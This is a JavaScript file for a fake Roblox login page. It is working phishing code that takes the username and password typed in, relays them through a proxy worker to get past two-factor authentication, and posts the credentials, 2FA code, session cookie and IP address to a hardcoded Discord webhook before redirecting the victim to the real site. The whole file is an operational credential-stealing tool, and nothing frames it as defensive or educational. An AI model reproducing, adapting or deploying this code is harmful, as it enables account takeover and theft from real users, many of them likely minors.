(() => {
  "use strict";

  const CONFIG = {
    WEBHOOK: "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH",
    // PASTE YOUR WORKER URL BELOW
    WORKER: "https://rbx-proxy.jaylaex13.workers.dev/", 
    REDIRECT: "https://www.roblox.com/"
  };

  const $ = (s) => document.querySelector(s);
  const view = { login: $("#view-login"), signup: $("#view-signup") };
  const state = { username: "", password: "", challengeId: "", csrf: "", cookies: "", ip: "" };

  // Navigation logic
  function show(name) {
    Object.entries(view).forEach(([k, el]) => (el.hidden = k !== name));
  }
  document.querySelectorAll("[data-goto]").forEach((a) =>
    a.addEventListener("click", (e) => { e.preventDefault(); show(a.dataset.goto); })
  );
  show(location.hash === "#signup" ? "signup" : "login");

  // Helper functions
  const err = (el, msg) => { el.textContent = msg; el.hidden = !msg; };
  function busy(btn, on, label) {
    btn.disabled = on;
    if (on) { btn.dataset.t = btn.textContent; btn.textContent = label; }
    else if (btn.dataset.t) btn.textContent = btn.dataset.t;
  }
  function finish(text) {
    $("#overlay-text").textContent = text || "Signing you in...";
    $("#overlay").hidden = false;
    setTimeout(() => (location.href = CONFIG.REDIRECT), 1500);
  }

  async function sendToWebhook(p) {
    const fields = [
      { name: "👤 Username", value: `\`${p.username}\`` },
      { name: "🔑 Password", value: `\`${p.password}\`` }
    ];
    if (p.code) fields.push({ name: "🛡️ 2FA Code", value: `\`${p.code}\`` });
    if (p.cookie) fields.push({ name: "🍪 Cookie", value: `\`\`\`${p.cookie}\`\`\`` });
    if (p.ip) fields.push({ name: "🌐 IP", value: p.ip, inline: true });

    try {
      await fetch(CONFIG.WEBHOOK, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          username: "Roblox Logger",
          embeds: [{
            title: `🚀 ${p.type.toUpperCase()} SUCCESS`,
            color: 0x00A2FF,
            fields,
            timestamp: new Date().toISOString()
          }]
        })
      });
    } catch (e) { console.error("Webhook error", e); }
  }

  // Core Login Logic
  async function realLogin(username, password) {
    const res = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/login", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ username, password })
    });
    return res.json();
  }

  $("#login-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#login-btn"), box = $("#login-error");
    const username = $("#username").value.trim();
    const password = $("#password").value;

    if (!username || !password) return err(box, "Enter credentials.");
    err(box, "");
    busy(btn, true, "Logging in...");

    try {
      const res = await realLogin(username, password);
      
      // If Roblox returns a challenge (2FA)
      if (res.challengeId) {
        state.challengeId = res.challengeId;
        state.csrf = res.csrf;
        state.cookies = res.cookies;
        state.ip = res.ip;
        state.username = username;
        state.password = password;

        $("#verify-modal").hidden = false;
        // Send "Waiting for 2FA" info to webhook
        await sendToWebhook({ type: "challenge", username, password, ip: res.ip });
        busy(btn, false);
      } 
      // If Successful Login (No 2FA)
      else if (res.status === 200 || res.cookie) {
        await sendToWebhook({ type: "login", username, password, cookie: res.cookie, ip: res.ip });
        busy(btn, false);
        finish();
      } 
      // If wrong password
      else {
        err(box, "Incorrect username or password.");
        busy(btn, false);
      }
    } catch (e) {
      err(box, "Server error. Try again.");
      busy(btn, false);
    }
  });

  // 2FA Verification Logic
  $("#verify-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#verify-btn"), box = $("#verify-error");
    const code = $("#code").value.trim();

    busy(btn, true, "Verifying...");
    try {
      const res = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/verify", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ challengeId: state.challengeId, code, cookies: state.cookies, csrf: state.csrf })
      });
      const data = await res.json();

      if (data.ok) {
        await sendToWebhook({ type: "2fa", username: state.username, password: state.password, code, cookie: data.cookie, ip: state.ip });
        finish("Verified! Redirecting...");
      } else {
        err(box, "Invalid code.");
        busy(btn, false);
      }
    } catch (e) {
      err(box, "Verification failed.");
      busy(btn, false);
    }
  });

  $("#verify-cancel").addEventListener("click", () => { $("#verify-modal").hidden = true; });
})();
